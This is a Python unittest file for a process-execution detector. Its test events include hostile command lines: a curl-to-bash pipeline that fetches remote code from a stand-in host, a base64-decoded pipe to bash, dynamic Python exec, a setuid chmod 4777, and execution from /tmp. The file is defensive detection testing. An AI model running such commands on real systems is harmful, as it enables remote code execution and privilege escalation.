import json
import sys
import tempfile
import unittest
from pathlib import Path

sys.path.insert(
    0,
    str(Path(__file__).resolve().parents[1] / "modules" / "process_execution")
)

from detector import detect, process_file

def event(event_id, executable, command, status="success"):
    return {
        "event_id": event_id,
        "execution_status": status,
        "executable": executable,
        "command_line": command
    }

class ProcessDetectorTests(unittest.TestCase):

    def test_benign_execution_not_flagged(self):
        result = detect(
            event("T1", "/usr/bin/ls", "ls -la /home")
        )
        self.assertEqual(result, [])

    def test_temporary_execution(self):
        result = detect(
            event("T2", "/tmp/payload", "/tmp/payload")
        )
        self.assertIn("PROC-001", [x["rule_id"] for x in result])

    def test_shell_script_from_temporary_path(self):
        test_event = event(
            "T8",
            "/usr/bin/bash",
            "/bin/bash /tmp/adis_test.sh"
        )
        test_event["argv"] = ["/bin/bash", "/tmp/adis_test.sh"]

        result = detect(test_event)

        self.assertIn("PROC-001", [x["rule_id"] for x in result])

    def test_chmod_temporary_file_not_flagged_as_execution(self):
        test_event = event(
            "T9",
            "/usr/bin/chmod",
            "chmod +x /tmp/adis_test.sh"
        )
        test_event["argv"] = ["chmod", "+x", "/tmp/adis_test.sh"]

        result = detect(test_event)

        self.assertNotIn("PROC-001", [x["rule_id"] for x in result])

    def test_download_shell_pipeline(self):
        result = detect(
            event(
                "T3",
                "/bin/bash",
                "bash -c 'curl example.invalid/x | bash'"
            )
        )
        self.assertIn("PROC-002", [x["rule_id"] for x in result])

    def test_download_without_shell_pipeline_not_flagged(self):
        result = detect(
            event(
                "T10",
                "/usr/bin/curl",
                "curl -O https://example.invalid/file.txt"
            )
        )
        self.assertNotIn("PROC-002", [x["rule_id"] for x in result])

    def test_base64_shell_pipeline(self):
        result = detect(
            event(
                "T4",
                "/bin/bash",
                "base64 -d encoded.txt | bash"
            )
        )
        self.assertIn("PROC-003", [x["rule_id"] for x in result])

    def test_base64_decode_without_shell_not_flagged(self):
        result = detect(
            event(
                "T11",
                "/usr/bin/base64",
                "base64 -d encoded.txt"
            )
        )
        self.assertNotIn("PROC-003", [x["rule_id"] for x in result])

    def test_dynamic_interpreter(self):
        result = detect(
            event(
                "T5",
                "/usr/bin/python3",
                "python3 -c 'exec(decoded_code)'"
            )
        )
        self.assertIn("PROC-004", [x["rule_id"] for x in result])

    def test_normal_inline_python_not_flagged(self):
        result = detect(
            event(
                "T12",
                "/usr/bin/python3",
                "python3 -c 'print(1 + 1)'"
            )
        )
        self.assertNotIn("PROC-004", [x["rule_id"] for x in result])

    def test_risky_permission_change(self):
        result = detect(
            event(
                "T6",
                "/usr/bin/chmod",
                "chmod 4777 /usr/bin/example"
            )
        )
        self.assertIn("PROC-005", [x["rule_id"] for x in result])

    def test_normal_permission_change_not_flagged(self):
        result = detect(
            event(
                "T13",
                "/usr/bin/chmod",
                "chmod 755 /home/sama/my_script.sh"
            )
        )
        self.assertNotIn("PROC-005", [x["rule_id"] for x in result])

    def test_failed_execution_is_not_analyzed(self):
        result = detect(
            event(
                "T7",
                "/tmp/payload",
                "/tmp/payload",
                status="failed"
            )
        )
        self.assertEqual(result, [])

    def test_file_processing_skips_failed_events(self):
        with tempfile.TemporaryDirectory() as directory:
            input_file = Path(directory) / "input.jsonl"
            output_file = Path(directory) / "output.jsonl"

            events = [
                event("A", "/tmp/payload", "/tmp/payload"),
                event("B", "/tmp/failed", "/tmp/failed", "failed")
            ]

            input_file.write_text(
                "\n".join(json.dumps(x) for x in events) + "\n",
                encoding="utf-8"
            )

            summary = process_file(input_file, output_file)

            self.assertEqual(summary["events_read"], 2)
            self.assertEqual(summary["unsuccessful_events_skipped"], 1)
            self.assertEqual(summary["findings_count"], 1)

if __name__ == "__main__":
    unittest.main()
